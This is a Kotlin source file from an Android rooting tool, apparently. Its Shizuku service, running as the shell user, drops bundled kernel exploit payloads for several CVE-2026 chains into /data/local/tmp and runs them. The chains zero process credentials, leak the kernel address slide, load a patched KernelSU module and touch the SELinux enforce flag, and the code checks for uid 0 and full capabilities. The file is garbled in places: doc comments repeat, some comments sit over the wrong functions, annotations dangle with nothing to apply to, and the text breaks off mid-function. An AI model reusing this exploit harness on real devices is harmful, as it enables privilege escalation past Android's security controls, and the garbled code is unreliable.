package top.honorhook.tools.ghostlock.shizuku

import android.content.Context
import android.os.Process
import androidx.annotation.Keep
import top.honorhook.tools.ghostlock.data.ManagerScanner
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.RandomAccessFile
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

/**
 * 临时 Root 的 Shizuku UserService（shell uid 进程）。
 *
 * 2026-11-29 用户指令「源码复制过来」：98260(zerocred) 与 99491(Aoki) 两条链的函数体
 * 逐字来自上游 `dada-cve-AN00` 的
 * `app/app/src/main/kotlin/com/ghostlock/app/shizuku/GhostlockUserService.kt`（HEAD b41d40c），
 * 只做三处本地化：包名、资产前缀加 `ghostlock/`（本仓资产都在 assets/ghostlock/）、
 * 去掉未移植后端的入口。其余后端（43499/89633/99233/98499/98937/99163）按用户指令不要。
 *
 * 内核适配面：两条链的内核相关数据全在资产里，不在代码里 ——
 * 98260：`cve98260/cve-2026-98260-zerocred`；99491：`cve99491-aoki/cve-2026-99491-exp`
 * （载荷）、`cve99491-aoki/profile`（slide 可省略，省略时用 98499 leak 现取）、
 * `cve99491-aoki/syms.txt`（ko 符号表）；98499 leak 本体 `cve98499/cve-2026-98499-poc`。
 * 换内核 = 换这几份资产，不需要改本文件。
 */
@Keep
class GhostlockUserService(private val context: Context) : IGhostlockUserService.Stub() {
    private val running = AtomicBoolean(false)

    /* 98260 载荷超过一个 binder 事务，先由 App 侧分块写进这里，runCve98260 再整体取走。 */
    private val payloadLock = Any()
    private val pendingPayload = ByteArrayOutputStream()

    private companion object {
        /** 非零但可重试：没命中，设备完好。 */
        const val EXIT_NO_MATCH = 2

        /** 98260 载荷 argv[1]：原地清 cred 的验证式 root。 */
        const val ModeZerocred = "zerocred"

        /* 98499 slide 提供者：载荷自己重试 8 次新的 uhid 设备（每次约 15s）；
         * service 侧对单次调用与整体取 slide 都设上限，避免卡死的 uhid 挂住后端。 */
        const val CVE98499_MAX_ATTEMPTS = 8
        const val CVE98499_ATTEMPT_TIMEOUT_MS = 120_000L
        const val CVE98499_TOTAL_TIMEOUT_MS = 180_000L

        val ANSI_REGEX = Regex("\u001B\\[[0-9;]*[A-Za-z]")
    }

    override fun runCve98260(
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ) {
        val payload = synchronized(payloadLock) {
            val bytes = pendingPayload.toByteArray()
            pendingPayload.reset()
            bytes
        }
        if (payload.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-98260 payload")
            callback.onComplete(1)
            return
        }
        if (!running.compareAndSet(false, true)) {
            callback.onLog("<s> error: another GhostLock process is already running")
            callback.onComplete(1)
            return
        }
        Thread({
            val exitCode = runCatching {
                require(Process.myUid() == Process.SHELL_UID) {
                    "Shizuku UserService uid=${Process.myUid()}, expected ${Process.SHELL_UID}"
                }
                val procStatus = File("/proc/self/status").readText()
                require(Regex("(?m)^Seccomp:\\s*0$").containsMatchIn(procStatus)) {
                    "Shizuku UserService is still seccomp-filtered"
                }
                callback.onLog("<s> CVE-2026-98260 Android port: uid=${Process.myUid()} Seccomp=0")
                val workDir = File("/data/local/tmp/ghostlock-app/cve98260").apply {
                    require(isDirectory || mkdirs()) { "cannot create $absolutePath" }
                }
                val payloadFile = writePayload(workDir, "cve-2026-98260-zerocred", payload)
                callback.onLog("<s> payload: ${payloadFile.absolutePath} (${payload.size}B, mode=zerocred)")
                runCve98260Zerocred(payloadFile, workDir, null, callback, statusCallback)
            }.getOrElse { error ->
                runCatching { callback.onLog("<s> error: ${error.message}") }
                1
            }
            running.set(false)
            runCatching { callback.onComplete(exitCode) }
        }, "ghostlock-cve98260-runner").start()
    }

    /**
     * CVE-2026-98260 Android port. The only escalation mode is `zerocred`:
     * zero the live cred in place, prove uid 0 from a probe shell and exit 0
     * (no legacy cred page, no module load, no park). `check` is a read-only
     * readiness probe and stays reachable when the caller passes it.
     */
    override fun beginCve98260() {
        synchronized(payloadLock) { pendingPayload.reset() }
    }

    override fun appendCve98260(chunk: ByteArray) {
        synchronized(payloadLock) { pendingPayload.write(chunk) }
    }

    /** Default CVE-2026-98260 path: zero the live cred in place (no legacy cred page,
     * no module load, no reboot), then let the payload exec a probe shell as
     * uid 0. Success is process exit 0 PLUS a verified marker: `ZEROCRED_OK`
     * or the payload's `verified: uid 0 with non-empty caps after exec` line.
     * A bare `probe worker uid=0` line is never enough: the worker also reports
     * uid 0 when SECURE_NOROOT left CapEff empty. The log is kept on failure.
     * The status is recorded on the existing `root` step so a panic mid-run
     * leaves it in_progress for the next launch. No `/proc/modules` polling. */
    private fun runCve98260Zerocred(
        payloadFile: File,
        workDir: File,
        debugDir: String?,
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ): Int {
        if (!debugDir.isNullOrEmpty()) callback.onLog("<s> debug dir: $debugDir")
        val logFile = File(workDir, "cve-2026-98260-zerocred.log")
        prepareLogFile(logFile)
        statusCallback.onStatus("root", "in_progress")
        /* The cred-only route never touches SELinux today, but the payload is
         * the only component that could: snapshot it and restore defensively,
         * exactly like the Aoki path. */
        val enforceBefore = readSelinuxEnforcing()
        callback.onLog(
            "<b> CVE-2026-98260 zerocred: in-place cred zero write (no legacy cred page); " +
                "slots=min exec=sh (probe)",
        )
        val process = ProcessBuilder(payloadFile.absolutePath, ModeZerocred)
            .directory(workDir)
            .redirectErrorStream(true)
            /* The mode-0 probe shell is non-interactive (`sh -c ...`); /dev/null
             * stdin also keeps a payload that falls back to the interactive
             * `sh -i` branch from parking on this service's inherited stdin
             * pipe, which made every run hit the 180 s timeout with a live
             * child left behind. */
            .redirectInput(ProcessBuilder.Redirect.from(File("/dev/null")))
            .redirectOutput(ProcessBuilder.Redirect.to(logFile))
            .apply {
                /* min = uid/gid + securebits slots only; sh = payload mode 0:
                 * exec a `sh -c` probe that prints ZEROCRED_OK and exits.
                 * "shell" execs `sh -i`, whose stdin wait hangs the payload. */
                environment()["CVE98260_ZEROCRED_SLOTS"] = "min"
                environment()["CVE98260_ZEROCRED_EXEC"] = "sh"
            }
            .start()
        val reader = Thread({
            tailSimpleLog(logFile, process, callback)
        }, "ghostlock-cve98260-zerocred-log").apply {
            isDaemon = true
            start()
        }
        var rooted = false
        try {
            if (!process.waitFor(180, TimeUnit.SECONDS)) {
                callback.onLog(
                    "<s> CVE-2026-98260 zerocred timed out after 180s; killed payload " +
                        "process tree (log: ${logFile.absolutePath})",
                )
                return EXIT_NO_MATCH
            }
            runCatching { reader.join(2_000) }
            val exit = process.exitValue()
            val text = runCatching { logFile.readText() }.getOrDefault("")
            /* Both markers are written only after the payload read the exec'd
             * probe shell's own /proc/self/status (uid 0 and non-empty
             * CapEff/CapPrm), and the payload exits 0 only on that path: the
             * caps-empty path prints no marker and exits 1. Matching the bare
             * `probe worker uid=0` line would accept the false positive. */
            val zerocredOk = text.contains("ZEROCRED_OK")
            val verified = zerocredOk ||
                Regex("verified: uid 0 with non-empty caps after exec").containsMatchIn(text)
            rooted = exit == 0 && verified
            callback.onLog(
                if (rooted) {
                    "<b> ROOT_SUCCESS backend=cve_2026_98260+zerocred (no module load)"
                } else {
                    "<s> CVE-2026-98260 zerocred: no root (exit=$exit ZEROCRED_OK=$zerocredOk); " +
                        "log kept at ${logFile.absolutePath}"
                },
            )
            if (rooted) launchKernelSuManager(null, callback)
            return if (rooted) 0 else EXIT_NO_MATCH
        } catch (error: Throwable) {
            runCatching { callback.onLog("<s> error: ${error.message}") }
            return 1
        } finally {
            /* The 180 s branch kills while the payload is still alive; this
             * covers an interrupt/exception too. On the normal exec=sh path the
             * payload reaps its probe child before exiting, so nothing outlives
             * it: a child left by a payload that exits 0 is reparented to init
             * and can no longer be reached from this service. */
            runCatching { if (process.isAlive) killProcessTree(process) }
            runCatching { reader.interrupt() }
            runCatching { restoreSelinuxEnforcing(enforceBefore, callback) }
            runCatching { statusCallback.onStatus("root", if (rooted) "completed" else "failed") }
        }
    }

    /**
     * Runs the stable 98499 slide provider (the payload retries 8 fresh uhid
     * devices internally, ~15 s per run): at most 8 service attempts, 120 s
     * per attempt and 180 s in total. Each attempt passes `--check-slide`, so
     * the payload reads the wacom OOB leak twice and only prints `SLIDE_OK`
     * when both reads agree. Parses `SLIDE_OK` and reports `SLIDE_FAIL reason=...`
     * in the log.
     */
    private fun acquireCve98499Slide(
        leak: File,
        workDir: File,
        callback: IGhostlockCallback,
        label: String = "CVE-2026-98499",
    ): Long? {
        val startedAt = System.nanoTime()
        var attempt = 0
        while (attempt < CVE98499_MAX_ATTEMPTS) {
            val elapsedMs = (System.nanoTime() - startedAt) / 1_000_000L
            val remainingMs = CVE98499_TOTAL_TIMEOUT_MS - elapsedMs
            if (remainingMs <= 0) break
            attempt++
            val capMs = minOf(CVE98499_ATTEMPT_TIMEOUT_MS, remainingMs)
            callback.onLog(
                "<b> $label: 98499 slide leak $attempt/$CVE98499_MAX_ATTEMPTS " +
                    "(${capMs / 1000}s cap, ${CVE98499_TOTAL_TIMEOUT_MS / 1000}s total)",
            )
            val diagnostic = File(workDir, "cve-2026-98499-slide-$attempt.log")
            prepareLogFile(diagnostic)
            val process = try {
                ProcessBuilder(leak.absolutePath, "--check-slide")
                    .directory(workDir)
                    .redirectErrorStream(true)
                    .redirectOutput(ProcessBuilder.Redirect.to(diagnostic))
                    .start()
            } catch (error: Exception) {
                callback.onLog("<s> error: $label: cannot start 98499 leak: ${error.message}")
                break
            }
            val reader = Thread({
                tailSimpleLog(diagnostic, process, callback)
            }, "ghostlock-cve98499-slide-log").apply {
                isDaemon = true
                start()
            }
            var timedOut = false
            if (!process.waitFor(capMs, TimeUnit.MILLISECONDS)) {
                timedOut = true
                process.destroyForcibly()
                callback.onLog(
                    "<s> error: $label: 98499 leak attempt $attempt timed out after ${capMs / 1000}s",
                )
            }
            runCatching { reader.join(2_000) }
            val text = logTail(diagnostic)
            val slide = parseSlide(text)
            if (slide != null) {
                callback.onLog("<s> $label: 98499 slide=0x" + java.lang.Long.toHexString(slide))
                return slide
            }
            val reason = parseSlideFailure(text) ?: if (timedOut) "timeout" else "no_slide"
            callback.onLog("<s> $label: 98499 leak attempt $attempt failed: reason=$reason")
        }
        return null
    }

    /** `SLIDE_OK slide=0x...` (new payload) or legacy `slide = 0x...`;
     * 2 MB aligned; zero means the flaky wacom bind. */

    /** `SLIDE_OK slide=0x...` (new payload) or legacy `slide = 0x...`;
     * 2 MB aligned; zero means the flaky wacom bind. */
    private fun parseSlide(text: String): Long? {
        val raw = Regex("(?m)^\\s*SLIDE_OK\\s+slide\\s*=\\s*(0x[0-9a-fA-F]+)")
            .find(text)?.groupValues?.get(1)
            ?: Regex("(?m)^\\s*slide\\s*=\\s*(0x[0-9a-fA-F]+)")
                .find(text)?.groupValues?.get(1)
            ?: return null
        val value = parseKernelAddress(raw) ?: return null
        if (value == 0L || (value and 0x1fffffL) != 0L) return null
        return value
    }

    /** Final `SLIDE_FAIL reason=no_node|text0|bind|slide_mismatch`. */

    /** Final `SLIDE_FAIL reason=no_node|text0|bind|slide_mismatch`. */
    private fun parseSlideFailure(text: String): String? =
        Regex("(?m)^\\s*SLIDE_FAIL\\s+reason\\s*=\\s*([a-zA-Z0-9_]+)")
            .findAll(text)
            .lastOrNull()
            ?.groupValues
            ?.get(1)

    private fun parseKernelAddress(text: String): Long? {
        val body = text.trim().removePrefix("0x").removePrefix("0X")
        if (body.isEmpty() || body.length > 16) return null
        if (!body.all { it.isDigit() || it.lowercaseChar() in 'a'..'f' }) return null
        return runCatching { java.lang.Long.parseUnsignedLong(body, 16) }.getOrNull()
    }

    override fun runCve99491Aoki(
        profile: ByteArray,
        syms: ByteArray,
        debugDir: String?,
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ): Int {
        val payload = synchronized(payloadLock) {
            val bytes = pendingPayload.toByteArray()
            pendingPayload.reset()
            bytes
        }
        if (payload.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-99491 Aoki payload")
            callback.onComplete(1)
            return 1
        }
        if (profile.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-99491 Aoki profile")
            callback.onComplete(1)
            return 1
        }
        if (syms.isEmpty()) {
            callback.onLog("<s> error: empty CVE-2026-99491 Aoki ko-syms table")
            callback.onComplete(1)
            return 1
        }
        if (!running.compareAndSet(false, true)) {
            callback.onLog("<s> error: another GhostLock process is already running")
            callback.onComplete(1)
            return 1
        }
        Thread({
            val exitCode = runCatching {
                runCve99491AokiBlocking(payload, profile, syms, debugDir, callback, statusCallback)
            }.getOrElse { error ->
                runCatching { callback.onLog("<s> error: ${error.message}") }
                1
            }
            running.set(false)
            runCatching { callback.onComplete(exitCode) }
        }, "ghostlock-cve99491-aoki-runner").start()
        return 0
    }

    /** CVE-2026-99491 Aoki route: the payload zeroes its own uid/euid/suid/
     * fsuid and execs one fixed shell command (no module, no KernelSU, no
     * reboot). The KASLR slide is taken from the verified CVE-2026-98499 wacom
     * leak because this payload's own single-node leak is unreliable on the
     * 6.6.118 boot; a profile that already carries `slide=` is used verbatim. */

    /** CVE-2026-99491 Aoki route: the payload zeroes its own uid/euid/suid/
     * fsuid and execs one fixed shell command (no module, no KernelSU, no
     * reboot). The KASLR slide is taken from the verified CVE-2026-98499 wacom
     * leak because this payload's own single-node leak is unreliable on the
     * 6.6.118 boot; a profile that already carries `slide=` is used verbatim. */
    private fun runCve99491AokiBlocking(
        payload: ByteArray,
        profile: ByteArray,
        syms: ByteArray,
        debugDir: String?,
        callback: IGhostlockCallback,
        statusCallback: IGhostlockStatusCallback,
    ): Int {
        require(Process.myUid() == Process.SHELL_UID) {
            "Shizuku UserService uid=${Process.myUid()}, expected ${Process.SHELL_UID}"
        }
        val procStatus = File("/proc/self/status").readText()
        require(Regex("(?m)^Seccomp:\\s*0$").containsMatchIn(procStatus)) {
            "Shizuku UserService is still seccomp-filtered"
        }
        val workDir = File("/data/local/tmp/ghostlock-app/cve99491-aoki").apply {
            require(isDirectory || mkdirs()) { "cannot create $absolutePath" }
        }
        hardenWorkDir(workDir)
        val payloadFile = writePayload(workDir, "cve-2026-99491-exp", payload)
        /* The payload only reads --syms; a canonical syms.txt keeps the path
         * stable no matter which kernel the app was built against. */
        val symsFile = File(workDir, "syms.txt")
        symsFile.writeBytes(syms)
        chmodOwnerOnly(symsFile)
        callback.onLog(
            "<s> CVE-2026-99491 Aoki payload=${payload.size}B " +
                "profile=${profile.size}B syms=${syms.size}B",
        )
        if (!debugDir.isNullOrEmpty()) callback.onLog("<s> debug dir: $debugDir")
        callback.onLog("<b> CVE-2026-99491 Aoki: cred-only root, one shell command (no module, no reboot)")

        var profileBytes = profile
        if (!Regex("(?m)^\\s*slide\\s*=").containsMatchIn(String(profile, Charsets.UTF_8))) {
            callback.onLog("<s> profile has no slide=; acquiring KASLR slide via CVE-2026-98499 leak")
            val leakFile = installCveAsset(
                "cve98499/cve-2026-98499-poc",
                workDir,
                "cve-2026-98499-poc",
                true,
            )
            val slide = acquireCve98499Slide(leakFile, workDir, callback, "CVE-2026-99491 Aoki")
            if (slide == null) {
                callback.onLog("<s> warning: no slide leaked; payload will try its own leak")
            } else {
                profileBytes = (
                    String(profile, Charsets.UTF_8).trimEnd() +
                        "\nslide=0x" + java.lang.Long.toHexString(slide) + "\n"
                    ).toByteArray(Charsets.UTF_8)
            }
        }
        val profileFile = File(workDir, "profile")
        profileFile.writeBytes(profileBytes)
        chmodOwnerOnly(profileFile)

        /* A cred-only run cannot restore the SELinux flag the way the KSU
         * late-load chain does, so remember it for the service-side fallback. */
        val enforceBefore = readSelinuxEnforcing()
        val shOut = File("/data/local/tmp/cve99491.sh.out")
        var rooted = false
        var proc: java.lang.Process? = null
        try {
        statusCallback.onStatus("root", "in_progress")
        val logFile = File(workDir, "cve-2026-99491-aoki.log")
        prepareLogFile(logFile)
        /* The payload writes the command's stdout here itself; delete the old
         * file first so a failed run cannot report a previous success. */
        runCatching { shOut.delete() }
        /* The exec'd root shell must expose the painted capability set: a
         * cred-only run that reaches uid 0 without CAP_SYS_MODULE cannot load
         * the module, so `grep Cap` is now part of the success evidence. */
        val command = "id; echo GLK_ROOT_CMD_OK; " +
            "grep -E '^(Uid|Gid):' /proc/self/status; " +
            "grep Cap /proc/self/status; echo CMD_DONE"
        val ksuMode = cve99491AokiKsuMode(workDir, callback)
        /* The payload parses --syms; CVE99491_SYMS in the environment was
         * never read, so the ko-syms asset was dead wiring until now. */
        val aokiProc = ProcessBuilder(payloadFile.absolutePath, "--syms", symsFile.absolutePath)
            .directory(workDir)
            .redirectErrorStream(true)
            .redirectOutput(ProcessBuilder.Redirect.to(logFile))
            .apply {
                environment()["GLK_ROOT_CMD"] = command
                /* ksu7-hardening (build/exp-root2-ksu7-hardening): default 1
                 * runs the in-process finit_module of the parent-patched ko;
                 * 0 is the caps-only smoke (KSU stage skipped). The old ksud
                 * late-load CLI stays opt-in via GLK_KSU_LATELOAD=1 only. */
                environment()["GLK_KSU_MODE"] = ksuMode
                environment()["CVE99491_PROFILE"] = profileFile.absolutePath
                environment()["CVE99491_SYMS"] = symsFile.absolutePath
            }
            .start()
        proc = aokiProc
        val reader = Thread({
            tailSimpleLog(logFile, aokiProc, callback)
        }, "ghostlock-cve99491-aoki-log").apply {
            isDaemon = true
            start()
        }
        val finished = aokiProc.waitFor(300, TimeUnit.SECONDS)
        if (!finished) {
            /* The payload may fork a root child; destroyForcibly alone only
             * reaps the direct child and leaves the tree holding the work dir. */
            killProcessTree(aokiProc)
            runCatching { reader.interrupt() }
            callback.onLog("<s> CVE-2026-99491 Aoki: timed out after 300s; killed payload process tree")
            runCatching { statusCallback.onStatus("root", "failed") }
            return EXIT_NO_MATCH
        }
        runCatching { reader.join(2_000) }
        val exit = aokiProc.exitValue()
        val shText = runCatching {
            if (shOut.isFile) shOut.readText() else ""
        }.getOrDefault("")
        val logText = runCatching { logFile.readText() }.getOrDefault("")
        if (shText.isNotBlank()) {
            callback.onLog("<b> CVE-2026-99491 Aoki root command output (/data/local/tmp/cve99491.sh.out):")
            shText.lineSequence().filter { it.isNotBlank() }.take(14).forEach {
                callback.onLog("<s>   $it")
            }
        } else {
            callback.onLog(
                "<s> warning: /data/local/tmp/cve99491.sh.out is missing " +
                    "(root command did not run, or the ksu8 payload dumped it into its log and cleaned it up)",
            )
        }
        /* ksu7 criteria are stricter than ksu6's "Uid: 0 0 0 0" alone: the
         * hardened payload prints `criteria: module_live=1 ksud=X_OK` and
         * `KSU_DONE rc=0` only after the in-process load succeeded, and the
         * exec'd shell must still carry the painted caps. The caps-only smoke
         * (mode 0) loads no module, so CapEff is the whole proof there.
         * ksu8 note: the payload deletes cve99491.sh.out after dumping its
         * content into the log ("---- …/cve99491.sh.out ----" section), and
         * prefixes its own lines with "[ksu] " (twice in the inline loader),
         * so Uid/Cap evidence is searched across shText+logText, the
         * KSU_DONE regex is unanchored, and EXP_RESULT is the payload's own
         * final verdict line. */
        val combined = shText + "\n" + logText
        val uidZero = Regex("(?m)^Uid:\\s*0\\s+0\\s+0\\s+0\\b").containsMatchIn(combined)
        val capsPainted = Regex("CapEff:\\s*0005000e0005000e\\b").containsMatchIn(combined)
        val ksuDoneRc = Regex("\\bKSU_DONE rc=(\\d+)").find(logText)
            ?.groupValues?.get(1)?.toIntOrNull()
        val ksuDone = ksuDoneRc == 0
        if (ksuDoneRc != null && ksuDoneRc != 0) {
            callback.onLog("<s> CVE-2026-99491 Aoki: payload reported KSU_DONE rc=$ksuDoneRc")
        }
        if (exit == 12) {
            callback.onLog("<s> CVE-2026-99491 Aoki: NEED_REBOOT (exit=12); reboot before retrying")
        }
        val moduleLive = Regex("criteria: module_live=1 ksud=\\S+_OK").containsMatchIn(logText)
        val expPass = Regex("(?m)^EXP_RESULT=PASS\\b").containsMatchIn(logText)
        val ksuOk = if (ksuMode == "0") capsPainted else ksuDone || moduleLive || expPass
        rooted = exit == 0 && uidZero && ksuOk
        if (capsPainted) {
            callback.onLog("<s> CVE-2026-99491 Aoki caps: CapEff=0005000e0005000e survived exec")
        }
        if (logText.contains("enforcing restore FAILED")) {
            callback.onLog(
                "<s> warning: payload reported enforcing restore FAILED; " +
                    "service-side restore runs in cleanup",
            )
        }
        statusCallback.onStatus("root", if (rooted) "completed" else "failed")
        callback.onLog(
            "<s> CVE-2026-99491 Aoki criteria: exit=$exit uid0=$uidZero mode=$ksuMode " +
                "caps=$capsPainted ksu_done=$ksuDone module_live=$moduleLive",
        )
        callback.onLog(
            if (rooted) "<s> CVE-2026-99491 Aoki: uid/euid/suid/fsuid all 0; root command done"
            else "<s> CVE-2026-99491 Aoki: root not confirmed (exit=$exit)",
        )
        if (rooted) launchKernelSuManager(null, callback)
        if (!rooted && exit == 12) return 12
        return if (rooted) 0 else if (exit != 0) exit else 1
        } catch (error: Throwable) {
            runCatching { callback.onLog("<s> error: ${error.message}") }
            runCatching { statusCallback.onStatus("root", "failed") }
            return 1
        } finally {
            try {
                proc?.let { if (it.isAlive) killProcessTree(it) }
                restoreSelinuxEnforcing(enforceBefore, callback)
                if (!rooted) cleanupAokiArtifacts(shOut, profileFile, symsFile, callback)
            } catch (cleanupError: Throwable) {
                runCatching { callback.onLog("<s> warning: Aoki cleanup failed: ${cleanupError.message}") }
            }
        }
    }

    /** GLK_KSU_MODE for the CVE-2026-99491 Aoki route: `1` (default) runs the
     * full KSU stage (parent-patched ko + in-process finit_module); `0` is the
     * caps-only smoke that stops after the credential paint. A field run can
     * select 0 without rebuilding the APK by writing "0" (or "1") into
     * /data/local/tmp/ghostlock-app/cve99491-aoki/ksu.mode before the run. */

    /** GLK_KSU_MODE for the CVE-2026-99491 Aoki route: `1` (default) runs the
     * full KSU stage (parent-patched ko + in-process finit_module); `0` is the
     * caps-only smoke that stops after the credential paint. A field run can
     * select 0 without rebuilding the APK by writing "0" (or "1") into
     * /data/local/tmp/ghostlock-app/cve99491-aoki/ksu.mode before the run. */
    private fun cve99491AokiKsuMode(workDir: File, callback: IGhostlockCallback): String {
        val raw = runCatching { File(workDir, "ksu.mode").readText().trim() }.getOrDefault("")
        val overridden = raw == "0" || raw == "1"
        callback.onLog(
            "<s> CVE-2026-99491 Aoki GLK_KSU_MODE=" + (if (overridden) raw else "1") +
                (if (overridden) " (from ksu.mode)" else " (default)"),
        )
        return if (overridden) raw else "1"
    }

    @Suppress("UNUSED_PARAMETER")

    /** Bring the KernelSU-family manager to the foreground once a chain
     * finishes: no exploit starts the manager itself, and the manager shows
     * its live status on open, so this is the closing step the user sees.
     * Uses the chain's explicit manager choice when it has one (98260's
     * picker), otherwise self-resolves via ManagerScanner. `am start -W`
     * from the shell uid starts exported launcher activities. */
    private fun launchKernelSuManager(managerPackage: String?, callback: IGhostlockCallback) {
        runCatching {
            val pm = context.packageManager
            val pkg = managerPackage
                ?: ManagerScanner.resolveKsud(pm, null, null)?.packageName
                ?: ManagerScanner.scan(pm, context.packageName).firstOrNull()?.packageName
            if (pkg.isNullOrBlank()) {
                callback.onLog("<s> KernelSU manager: none installed; skipping launch")
                return
            }
            val component = runProbe(
                listOf(
                    "cmd", "package", "resolve-activity", "--brief",
                    "-c", "android.intent.category.LAUNCHER", pkg,
                ),
            )?.lineSequence()?.lastOrNull { it.contains("/") }?.trim()
            if (component == null) {
                callback.onLog("<s> KernelSU manager: $pkg has no launcher activity; skipping launch")
                return
            }
            val out = runProbe(listOf("am", "start", "-W", "-n", component))
            val status = out?.lineSequence()?.firstOrNull { it.startsWith("Status:") } ?: "(no output)"
            callback.onLog("<s> KernelSU manager launched: $component [$status]")
        }.onFailure { error ->
            runCatching { callback.onLog("<s> warning: manager launch failed: ${error.message}") }
        }
    }

    /** Last 64 KiB of the payload log: enough for the [A]/[B]/[C] verdict. */
    private fun runProbe(command: List<String>): String? = runCatching {
        val process = ProcessBuilder(command).redirectErrorStream(true).start()
        if (!process.waitFor(15, TimeUnit.SECONDS)) {
            process.destroyForcibly()
            return@runCatching null
        }
        process.inputStream.bufferedReader().readText().trim().takeIf { it.isNotEmpty() }
    }.getOrNull()

    /** Bring the KernelSU-family manager to the foreground once a chain
     * finishes: no exploit starts the manager itself, and the manager shows
     * its live status on open, so this is the closing step the user sees.
     * Uses the chain's explicit manager choice when it has one (98260's
     * picker), otherwise self-resolves via ManagerScanner. `am start -W`
     * from the shell uid starts exported launcher activities. */

    /** Writes one packaged asset owner-only, 0755 when executable. */
    private fun installCveAsset(
        assetPath: String,
        workDir: File,
        name: String,
        executable: Boolean,
    ): File {
        val bytes = context.assets.open(assetPath).use { it.readBytes() }
        val temporary = File(workDir, "$name.tmp")
        val target = File(workDir, name)
        temporary.writeBytes(bytes)
        if (target.exists() && !target.delete()) {
            throw IllegalStateException("cannot replace ${target.absolutePath}")
        }
        require(temporary.renameTo(target)) { "cannot install ${target.absolutePath}" }
        require(target.setReadable(true, false)) { "cannot chmod ${target.absolutePath}" }
        require(target.setWritable(true, true)) { "cannot chmod ${target.absolutePath}" }
        require(target.setExecutable(executable, false)) { "cannot chmod ${target.absolutePath}" }
        return target
    }

    /**
     * @deprecated CVE-2026-99491 probe stage retired 2026-11-28: the read-only
     * probe failed on the 6.6.118 image and is not a chain dependency. The
     * AIDL declaration and transaction id 10 are kept only so the binder
     * interface keeps stable numbers; the enum entry, UI item and
     * Repository/Runner wiring are gone, so no app caller can reach this stub.
     * Only the Aoki variant (id 13) is offered. See
     * docs/deprecated-cves-2026-11-28.md.
     */
    @Deprecated("Retired: failed probe variant; only the Aoki route is kept")

    /**
     * The shared payload root is created with umask 0 (0777). Logs and injected
     * profiles carry kernel pointers, and a world-writable parent lets another
     * app swap a work dir for a symlink between mkdirs() and exec. Collapse the
     * root to owner-only and refuse a work dir that already resolves elsewhere.
     */
    private fun hardenWorkDir(workDir: File) {
        check(workDir.canonicalPath == workDir.absolutePath) {
            "unsafe work dir: ${workDir.absolutePath}"
        }
        workDir.parentFile?.let { root ->
            check(root.canonicalPath == root.absolutePath) {
                "unsafe payload root: ${root.absolutePath}"
            }
            runCatching {
                root.setReadable(true, true)
                root.setWritable(true, true)
                root.setExecutable(true, true)
            }
        }
        runCatching {
            workDir.setReadable(true, true)
            workDir.setWritable(true, true)
            workDir.setExecutable(true, true)
        }
    }

    /** Creates the payload log owner-only before the child inherits the fd.
     * The Shizuku service runs with umask 0, so a bare Redirect.to() would
     * leave kernel pointers world-readable in /data/local/tmp. */

    /** Creates the payload log owner-only before the child inherits the fd.
     * The Shizuku service runs with umask 0, so a bare Redirect.to() would
     * leave kernel pointers world-readable in /data/local/tmp. */
    private fun prepareLogFile(logFile: File) {
        runCatching { logFile.delete() }
        runCatching {
            logFile.createNewFile()
            logFile.setReadable(true, true)
            logFile.setWritable(true, true)
        }
    }

    /** Strict chmod 0600: clears the group/other bits that umask 0 leaves. */

    /** Strict chmod 0600: clears the group/other bits that umask 0 leaves. */
    private fun chmodOwnerOnly(file: File) {
        require(file.setReadable(false, false) && file.setWritable(false, false)) {
            "cannot chmod ${file.absolutePath}"
        }
        require(file.setReadable(true, true) && file.setWritable(true, true)) {
            "cannot chmod ${file.absolutePath}"
        }
    }

    /** SELinux enforcing flag read before a cred-only run, for the fallback. */

    /** SELinux enforcing flag read before a cred-only run, for the fallback. */
    private fun readSelinuxEnforcing(): String? =
        runCatching { File("/sys/fs/selinux/enforce").readText().trim() }.getOrNull()

    /** Service-side SELinux fallback: only the KSU late-load payload restores
     * `enforce` itself; the cred-only route relies on this after the run. */

    /** Service-side SELinux fallback: only the KSU late-load payload restores
     * `enforce` itself; the cred-only route relies on this after the run. */
    private fun restoreSelinuxEnforcing(original: String?, callback: IGhostlockCallback) {
        if (original != "1") return
        val current = runCatching { File("/sys/fs/selinux/enforce").readText().trim() }.getOrNull()
        if (current == "1") {
            callback.onLog("<s> selinux: enforcing already restored (1)")
            return
        }
        val wrote = runCatching { File("/sys/fs/selinux/enforce").writeText("1\n") }.isSuccess
        val after = runCatching { File("/sys/fs/selinux/enforce").readText().trim() }.getOrNull()
        callback.onLog(
            if (after == "1") "<s> selinux: enforcing restored (1)"
            else "<s> warning: selinux enforcing restore failed (wrote=$wrote now=$after)",
        )
    }

    /** Kill a payload and every process it forked; destroyForcibly alone only
     * reaps the direct child and can leave a root grandchild behind.
     *
     * Process.descendants() is a Java 9 API whose ProcessHandle return type is
     * missing from the Android compile surface, so the tree walk is reflective;
     * any reflection miss still falls back to killing the direct child. */

    /** Kill a payload and every process it forked; destroyForcibly alone only
     * reaps the direct child and can leave a root grandchild behind.
     *
     * Process.descendants() is a Java 9 API whose ProcessHandle return type is
     * missing from the Android compile surface, so the tree walk is reflective;
     * any reflection miss still falls back to killing the direct child. */
    private fun killProcessTree(process: java.lang.Process) {
        runCatching {
            val stream = java.lang.Process::class.java
                .getMethod("descendants")
                .invoke(process)
            val streamClass = Class.forName("java.util.stream.Stream")
            val iterator = streamClass.getMethod("iterator").invoke(stream)
            val iteratorClass = Class.forName("java.util.Iterator")
            val hasNext = iteratorClass.getMethod("hasNext")
            val next = iteratorClass.getMethod("next")
            val destroyForcibly = Class.forName("java.lang.ProcessHandle")
                .getMethod("destroyForcibly")
            while (hasNext.invoke(iterator) as Boolean) {
                destroyForcibly.invoke(next.invoke(iterator))
            }
            runCatching { streamClass.getMethod("close").invoke(stream) }
        }
        process.destroyForcibly()
        runCatching { process.waitFor(5, TimeUnit.SECONDS) }
    }

    /** Failure-path cleanup: sh.out, the work-dir profile and ko-syms are
     * secrets and must not linger in /data/local/tmp after a miss. */

    /** Failure-path cleanup: sh.out, the work-dir profile and ko-syms are
     * secrets and must not linger in /data/local/tmp after a miss. */
    private fun cleanupAokiArtifacts(
        shOut: File,
        profileFile: File,
        symsFile: File,
        callback: IGhostlockCallback,
    ) {
